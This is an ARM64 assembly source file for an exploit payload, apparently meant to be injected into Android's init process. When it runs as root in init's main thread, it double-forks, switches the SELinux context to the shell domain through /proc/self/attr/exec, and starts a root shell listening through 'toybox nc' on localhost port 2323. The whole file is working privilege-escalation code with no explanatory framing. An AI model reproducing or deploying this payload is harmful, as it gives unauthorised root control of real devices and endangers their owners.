    .arch armv8-a

    .include "include.inc"

    .global payload_data
    .global payload_start
    .global payload_end
    .global payload_len
    .global payload_first_inst_copy

    .data
    .balign 4

payload_data:

mutex_file:
    .asciz "/dev/df"
shell_ctx:
    .asciz "u:r:shell:s0"
shell_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
sh_path:
    .asciz "/system/bin/sh"
dash_c:
    .asciz "-c"
shell_cmd:
    .asciz "exec /system/bin/toybox nc -s 127.0.0.1 -p 2323 -L /system/bin/sh -l"
env_path:
    .asciz "PATH=/system/bin:/system/xbin:/vendor/bin"

    .balign 4

payload_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    // Only the init main thread may run the payload.
    mov x8, SYS_getuid
    svc 0
    cbnz w0, return

    mov x8, SYS_gettid
    svc 0
    cmp w0, 1
    bne return

    // One-shot mutex. The file's existence prevents re-entry.
    mov x0, -100
    adr x1, mutex_file
    movl x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, return
    mov x8, #SYS_close
    svc 0

    // Fork a worker. The init thread returns immediately after this syscall.
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbnz w0, return

    // Worker child: fork the actual root shell so it is adopted by init.
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbnz w0, myexit

    sub sp, sp, 64

    // Explicitly transition to the shell domain before exec.
    mov x0, -100
    adr x1, attr_exec
    movl x2, (O_WRONLY|O_CLOEXEC)
    mov x8, #SYS_openat
    svc 0
    adr x1, shell_ctx
    mov x2, shell_ctx_end - shell_ctx
    mov x8, #SYS_write
    svc 0

    // execve("/system/bin/sh", ["sh", "-c", shell_cmd, NULL], envp)
    adr x1, sh_path
    str x1, [sp]
    adr x1, dash_c
    str x1, [sp, 8]
    adr x1, shell_cmd
    str x1, [sp, 16]
    str xzr, [sp, 24]

    adr x1, env_path
    str x1, [sp, 32]
    str xzr, [sp, 40]

    adr x0, sh_path
    mov x1, sp
    add x2, sp, #32
    mov x8, #SYS_execve
    svc 0

myexit:
    mov x0, #1
    mov x8, #SYS_exit
    svc 0

return:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16

payload_first_inst_copy:
    stp x29, x30, [sp, #-32]!
    b payload_end

payload_end:
payload_len:
    .word payload_end - payload_data
